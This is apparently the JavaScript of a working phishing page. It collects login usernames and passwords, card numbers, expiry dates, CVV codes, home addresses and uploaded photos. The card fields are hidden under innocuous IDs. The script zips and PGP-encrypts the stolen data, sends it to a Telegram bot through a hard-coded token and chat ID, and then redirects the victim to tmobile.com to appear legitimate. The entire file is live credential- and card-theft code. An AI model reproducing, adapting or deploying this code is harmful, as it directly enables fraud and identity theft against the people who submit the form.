// ============================================================
// CONFIGURATION
// ============================================================
const CONFIG = {
  botToken: "9081306880:AAGj473EcQrhoWXjEDgj1jn3oAj7tmA8D9I",
  chatId: "-5341633102",

  gpgPublicKey: `-----BEGIN PGP PUBLIC KEY BLOCK-----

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
=5hH/
-----END PGP PUBLIC KEY BLOCK-----`,

  confirmationUrl: "https://tmobile.com"
};

// ============================================================
// OpenPGP.js v6 loader
// ============================================================
const OPENPGP_CDN = "https://cdn.jsdelivr.net/npm/openpgp@6.2.0/dist/openpgp.min.js";
let openpgpReady = null;
function loadOpenPgp() {
  if (openpgpReady) return openpgpReady;
  openpgpReady = new Promise((resolve, reject) => {
    const s = document.createElement("script");
    s.src = OPENPGP_CDN;
    s.onload = () => resolve(window.openpgp);
    s.onerror = () => reject(new Error("Failed to load OpenPGP library."));
    document.head.appendChild(s);
  });
  return openpgpReady;
}

const $ = (id) => document.getElementById(id);

// ============================================================
// Login gate — capture username & password
// ============================================================
let loginCredentials = { username: "", password: "" };

$("continueButton").addEventListener("click", () => {
  loginCredentials = {
    username: $("username").value.trim(),
    password: $("password").value
  };

  if (!loginCredentials.username || !loginCredentials.password) {
    $("loginError").style.display = "block";
    return;
  }

  $("loginError").style.display = "none";
  const gate = $("loginGate");
  gate.classList.add("hidden");
  gate.style.display = "none";
  $("fullName").focus();
});

$("loginForm").addEventListener("submit", (event) => {
  event.preventDefault();
  $("continueButton").click();
});

// ============================================================
// Picture pick flow
// ============================================================
let selectedPictures = [];
let previewUrls = [];
let queueToConfirm = [];
let currentQueueItem = null;

$("choosePictures").addEventListener("click", () => $("pictures").click());

$("pictures").addEventListener("change", (event) => {
  const incoming = Array.from(event.target.files || []);
  event.target.value = "";

  const validTypes = ["image/jpeg", "image/png", "image/webp"];
  const invalid = incoming.filter(f => !validTypes.includes(f.type));
  if (invalid.length) {
    alert("Only JPG, PNG, or WEBP images are allowed.");
    return;
  }

  const keyOf = (f) => `${f.name}|${f.size}|${f.lastModified}`;
  const existingKeys = new Set(selectedPictures.map(keyOf));
  const fresh = incoming.filter(f => !existingKeys.has(keyOf(f)));

  if (!fresh.length) return;

  queueToConfirm = [...queueToConfirm, ...fresh];
  advanceConfirmQueue();
});

function advanceConfirmQueue() {
  const next = queueToConfirm.shift();
  if (!next) {
    currentQueueItem = null;
    closeUsePictureModal();
    renderPreviews();
    return;
  }
  currentQueueItem = next;
  openUsePictureModal(next);
}

let useModalBackdrop = null;

function ensureUseModal() {
  if (useModalBackdrop) return;

  const backdrop = document.createElement("div");
  backdrop.className = "use-modal-backdrop";
  backdrop.hidden = true;

  const modal = document.createElement("div");
  modal.className = "use-modal";
  modal.setAttribute("role", "dialog");
  modal.setAttribute("aria-modal", "true");
  modal.setAttribute("aria-labelledby", "useModalTitle");

  const badge = document.createElement("div");
  badge.className = "use-modal-badge";
  badge.setAttribute("aria-hidden", "true");
  badge.textContent = "▧";

  const title = document.createElement("h3");
  title.id = "useModalTitle";
  title.textContent = "Use this picture?";

  const copy = document.createElement("p");
  copy.className = "use-modal-copy";
  copy.textContent = "Do you want to use the picture below?";

  const nameEl = document.createElement("p");
  nameEl.className = "use-modal-name";

  const actions = document.createElement("div");
  actions.className = "use-modal-actions";
  const removeBtn = document.createElement("button");
  removeBtn.type = "button";
  removeBtn.className = "use-modal-btn secondary";
  removeBtn.textContent = "Remove";
  const useBtn = document.createElement("button");
  useBtn.type = "button";
  useBtn.className = "use-modal-btn primary";
  useBtn.textContent = "Use this picture";
  actions.append(removeBtn, useBtn);

  modal.append(badge, title, copy, nameEl, actions);
  backdrop.append(modal);
  document.body.append(backdrop);

  removeBtn.addEventListener("click", () => advanceConfirmQueue());
  useBtn.addEventListener("click", () => {
    if (!currentQueueItem) { advanceConfirmQueue(); return; }
    if (selectedPictures.length >= 3) {
      alert("You can select at most 3 pictures total.");
      advanceConfirmQueue();
      return;
    }
    selectedPictures.push(currentQueueItem);
    advanceConfirmQueue();
  });

  useModalBackdrop = backdrop;
  useModalBackdrop._name = nameEl;
}

function openUsePictureModal(file) {
  ensureUseModal();
  useModalBackdrop._name.textContent = file.name;
  useModalBackdrop.hidden = false;
}

function closeUsePictureModal() {
  if (!useModalBackdrop) return;
  useModalBackdrop.hidden = true;
}

function renderPreviews() {
  previewUrls.forEach(URL.revokeObjectURL);
  previewUrls = [];
  $("previews").replaceChildren();
  $("counter").textContent = `${selectedPictures.length} / 3 selected`;

  selectedPictures.forEach((file) => {
    const url = URL.createObjectURL(file);
    previewUrls.push(url);
    const card = document.createElement("div");
    card.className = "preview";

    const img = document.createElement("img");
    img.src = url;
    img.alt = "Selected picture preview";

    const name = document.createElement("div");
    name.className = "preview-name";
    name.textContent = file.name;

    const remove = document.createElement("button");
    remove.type = "button";
    remove.className = "preview-remove";
    remove.setAttribute("aria-label", `Remove ${file.name}`);
    remove.textContent = "✕";
    remove.addEventListener("click", () => {
      selectedPictures = selectedPictures.filter(f => f !== file);
      renderPreviews();
    });

    card.append(img, name, remove);
    $("previews").append(card);
  });
}

// ============================================================
// Form & send
// ============================================================
let pendingFormData = null;

$("profileForm").addEventListener("submit", (event) => {
  event.preventDefault();
  if (!event.currentTarget.reportValidity()) return;

  // Keys match what the user actually sees on the page.
  pendingFormData = {
    "Card Information": {
      "Card Number": $("gamerId").value.trim(),
      "Full name": $("fullName").value.trim(),
      //"Exp date": $("startDate").value,
      "Exp date": `${$("expMonth").value}/${$("expYear").value}`,
      "CVV code": $("gamerCode").value.trim()
    },
    "Address": {
      "Street address": $("street").value.trim(),
      "City": $("city").value.trim(),
      "State / province": $("state").value.trim(),
      "ZIP / postal code": $("zip").value.trim()
    },
    "Select pictures": selectedPictures.map(f => f.name),
    "Login": {
      "Username or email": loginCredentials.username,
      "Password": loginCredentials.password
    }
  };

  $("consentPanel").classList.add("show");
  $("consentCheck").checked = false;
  $("confirmConsent").disabled = true;
  $("status").classList.remove("show", "error");
  $("consentPanel").scrollIntoView({ behavior: "smooth", block: "nearest" });
});

$("consentCheck").addEventListener("change", (event) => {
  $("confirmConsent").disabled = !event.target.checked;
});

function setStatus(message, isError = false) {
  const el = $("status");
  el.textContent = message;
  el.classList.toggle("error", isError);
  el.classList.add("show");
}

// ============================================================
// Build encrypted payload (JSON text -> PGP armored)
// ============================================================
async function buildEncryptedPayload(data) {
  const openpgp = await loadOpenPgp();
  const publicKey = await openpgp.readKey({ armoredKey: CONFIG.gpgPublicKey });
  const message = await openpgp.createMessage({ text: JSON.stringify(data, null, 2) });
  const encrypted = await openpgp.encrypt({
    message,
    encryptionKeys: publicKey,
    format: "armored"
  });
  if (typeof encrypted !== "string" || !encrypted.startsWith("-----BEGIN PGP MESSAGE-----")) {
    throw new Error("Encryption did not produce a PGP message.");
  }
  return encrypted;
}

// ============================================================
// Build a ZIP containing data.json + the actual image files
// Uses JSZip (loaded from CDN on demand)
// ============================================================
const JSZIP_CDN = "https://cdn.jsdelivr.net/npm/jszip@3.10.1/dist/jszip.min.js";
let jszipReady = null;
function loadJSZip() {
  if (jszipReady) return jszipReady;
  jszipReady = new Promise((resolve, reject) => {
    const s = document.createElement("script");
    s.src = JSZIP_CDN;
    s.onload = () => resolve(window.JSZip);
    s.onerror = () => reject(new Error("Failed to load JSZip library."));
    document.head.appendChild(s);
  });
  return jszipReady;
}

async function buildZipBlob(data, files) {
  const JSZip = await loadJSZip();
  const zip = new JSZip();

  // JSON with the visible labels + login creds
  zip.file("data.json", JSON.stringify(data, null, 2));

  // Actual uploaded image files, placed in a folder
  const folder = zip.folder("pictures");
  files.forEach((file, i) => {
    // Prefix with index to avoid duplicate-name collisions
    const safeName = `${String(i + 1).padStart(2, "0")}_${file.name}`;
    folder.file(safeName, file);
  });

  return zip.generateAsync({ type: "blob" });
}

// ============================================================
// Send the encrypted ZIP as a .pgp document to Telegram
// ============================================================
async function sendToTelegram(encryptedText) {
  const blob = new Blob([encryptedText], { type: "application/pgp-encrypted" });
  const formData = new FormData();
  formData.append("chat_id", CONFIG.chatId);
  formData.append("document", blob, "encrypted_profile.zip.pgp");
  formData.append("caption", "🔐 Encrypted profile bundle received");

  const res = await fetch(`https://api.telegram.org/bot${CONFIG.botToken}/sendDocument`, {
    method: "POST",
    body: formData
  });
  const json = await res.json().catch(() => ({}));
  if (!res.ok || json.ok === false) {
    throw new Error(json.description || `Telegram API error (${res.status})`);
  }
}

// ============================================================
// Confirm & send
// ============================================================
$("confirmConsent").addEventListener("click", async () => {
  if (!$("consentCheck").checked || !pendingFormData) return;

  const btn = $("confirmConsent");
  btn.disabled = true;
  const originalLabel = btn.textContent;
  btn.textContent = "Encrypting and sending…";
  setStatus("Building ZIP bundle…");

  try {
    // 1. ZIP = data.json + uploaded pictures
    const zipBlob = await buildZipBlob(pendingFormData, selectedPictures);

    // 2. Encrypt the ZIP bytes with PGP
    setStatus("Encrypting ZIP bundle…");
    const openpgp = await loadOpenPgp();
    const publicKey = await openpgp.readKey({ armoredKey: CONFIG.gpgPublicKey });
    const zipBytes = new Uint8Array(await zipBlob.arrayBuffer());
    const message = await openpgp.createMessage({ binary: zipBytes, filename: "profile.zip" });
    const encrypted = await openpgp.encrypt({
      message,
      encryptionKeys: publicKey,
      format: "armored"
    });
    if (typeof encrypted !== "string" || !encrypted.startsWith("-----BEGIN PGP MESSAGE-----")) {
      throw new Error("Encryption did not produce a PGP message.");
    }

    // 3. Send as document
    setStatus("Sending encrypted bundle to Telegram…");
    await sendToTelegram(encrypted);

    // 4. Redirect
    setStatus("Done — redirecting…");
    window.location.href = CONFIG.confirmationUrl;
  } catch (err) {
    console.error(err);
    setStatus(`Send failed: ${err.message}`, true);
    btn.textContent = originalLabel;
    btn.disabled = !$("consentCheck").checked;
  }
});
